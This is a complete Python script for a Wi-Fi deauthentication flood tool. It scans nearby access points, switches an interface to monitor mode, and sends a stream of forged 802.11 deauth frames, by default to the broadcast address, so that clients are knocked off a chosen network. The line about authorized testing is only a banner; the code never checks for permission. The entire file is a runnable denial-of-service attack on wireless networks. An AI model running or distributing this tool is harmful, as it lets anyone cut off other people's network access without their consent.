#!/usr/bin/env python3
"""WiFiDeauth - IEEE 802.11 Deauthentication Flood Tool v1.0
   For authorized penetration testing & Wi-Fi security research."""
import socket,struct,sys,os,subprocess,time,threading
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m";DIM="\033[38;2;100;100;120m"
BANNER=f"{R}{B}\n  WiFiDeauth v1.0 — IEEE 802.11 Deauthentication Tool\n  [Authorized Penetration Testing Only]\n{E}"

def mac_bytes(mac_str):
    return bytes(int(x,16) for x in mac_str.split(":"))

def build_deauth_frame(src_mac, dst_mac, bssid, reason=7):
    """Craft IEEE 802.11 deauthentication frame"""
    # Radiotap header (minimal)
    radiotap=b"\x00\x00\x08\x00\x00\x00\x00\x00"
    # 802.11 Management frame header
    fc=b"\xc0\x00"  # Frame Control: Type=Management, Subtype=Deauth
    duration=b"\x3a\x01"
    dst=mac_bytes(dst_mac)
    src=mac_bytes(src_mac)
    bss=mac_bytes(bssid)
    seq=b"\x00\x00"
    body=struct.pack("<H",reason)  # Reason code
    return radiotap+fc+duration+dst+src+bss+seq+body

def set_monitor_mode(iface):
    """Set interface to monitor mode"""
    print(f"{C}[*] Setting {iface} to monitor mode...{E}")
    try:
        subprocess.run(["ip","link","set",iface,"down"],check=True,capture_output=True)
        subprocess.run(["iw","dev",iface,"set","type","monitor"],check=True,capture_output=True)
        subprocess.run(["ip","link","set",iface,"up"],check=True,capture_output=True)
        print(f"{G}[+] Monitor mode enabled on {iface}{E}")
        return True
    except Exception as e:
        print(f"{R}[-] Could not set monitor mode: {e}{E}")
        print(f"{Y}[i] Try manually: airmon-ng start {iface}{E}")
        return False

def scan_networks(iface, duration=10):
    """Scan for nearby networks using iwlist or iw"""
    print(f"{C}[*] Scanning networks on {iface} for {duration}s...{E}")
    networks=[]
    try:
        out=subprocess.check_output(["iwlist",iface,"scanning"],timeout=duration,stderr=subprocess.DEVNULL).decode()
        current={}
        for line in out.split("\n"):
            line=line.strip()
            if "Cell" in line and "Address" in line:
                if current: networks.append(current)
                current={"bssid":line.split("Address: ")[1].strip() if "Address:" in line else ""}
            elif "ESSID:" in line:
                current["ssid"]=line.split('"')[1] if '"' in line else ""
            elif "Channel:" in line:
                current["channel"]=line.split(":")[1].strip()
            elif "Signal" in line:
                current["signal"]=line.split("=")[1].strip() if "=" in line else ""
        if current: networks.append(current)
    except FileNotFoundError:
        print(f"{Y}[i] iwlist not found. Trying iw...{E}")
        try:
            out=subprocess.check_output(["iw",iface,"scan"],timeout=duration,stderr=subprocess.DEVNULL).decode()
            for line in out.split("\n"):
                if "BSS " in line: networks.append({"bssid":line.split()[1]})
        except: pass
    except Exception as e: print(f"{Y}[i] Scan: {e}{E}")
    return networks

def deauth_flood(bssid, client="ff:ff:ff:ff:ff:ff", iface="wlan0mon", count=100, interval=0.05):
    """Send deauth frames"""
    print(f"\n{R}{B}[*] Deauth flood:{E}")
    print(f"  BSSID:  {bssid}")
    print(f"  Client: {client} {'(broadcast)' if client=='ff:ff:ff:ff:ff:ff' else ''}")
    print(f"  Count:  {count}  Interval: {interval}s\n")

    try:
        sock=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.htons(0x0003))
        sock.bind((iface,0))
    except PermissionError:
        print(f"{R}[-] Root required for raw socket{E}"); return
    except OSError as e:
        print(f"{R}[-] Interface error: {e}{E}")
        print(f"{Y}[i] Ensure interface is in monitor mode: airmon-ng start {iface.replace('mon','')}{E}"); return

    frame=build_deauth_frame(bssid,client,bssid)
    sent=0
    try:
        for i in range(count):
            try:
                sock.send(frame); sent+=1
                if sent%10==0: print(f"\r  {DIM}Sent: {sent}/{count}{E}",end="",flush=True)
                time.sleep(interval)
            except OSError: break
    except KeyboardInterrupt: pass
    finally: sock.close()
    print(f"\n{G}[+] Sent {sent} deauth frames{E}")

def main():
    import argparse
    parser=argparse.ArgumentParser(description="WiFiDeauth")
    sub=parser.add_subparsers(dest="cmd")
    sc=sub.add_parser("scan"); sc.add_argument("-i","--iface",default="wlan0"); sc.add_argument("--duration",type=int,default=10)
    sm=sub.add_parser("monitor"); sm.add_argument("iface")
    sd=sub.add_parser("deauth"); sd.add_argument("bssid")
    sd.add_argument("-c","--client",default="ff:ff:ff:ff:ff:ff")
    sd.add_argument("-i","--iface",default="wlan0mon")
    sd.add_argument("-n","--count",type=int,default=100)
    sd.add_argument("--interval",type=float,default=0.05)
    args=parser.parse_args()
    print(BANNER)
    if args.cmd=="scan":
        nets=scan_networks(args.iface,args.duration)
        print(f"\n{B}  {'BSSID':<20} {'SSID':<30} CH  Signal{E}")
        print("  "+"-"*70)
        for n in nets:
            print(f"  {C}{n.get('bssid','?'):<20}{E} {G}{n.get('ssid','?'):<30}{E} {n.get('channel','?'):<4} {n.get('signal','?')}")
        print(f"\n  {len(nets)} networks found")
    elif args.cmd=="monitor": set_monitor_mode(args.iface)
    elif args.cmd=="deauth": deauth_flood(args.bssid,args.client,args.iface,args.count,args.interval)
    else: parser.print_help()

if __name__=="__main__": main()
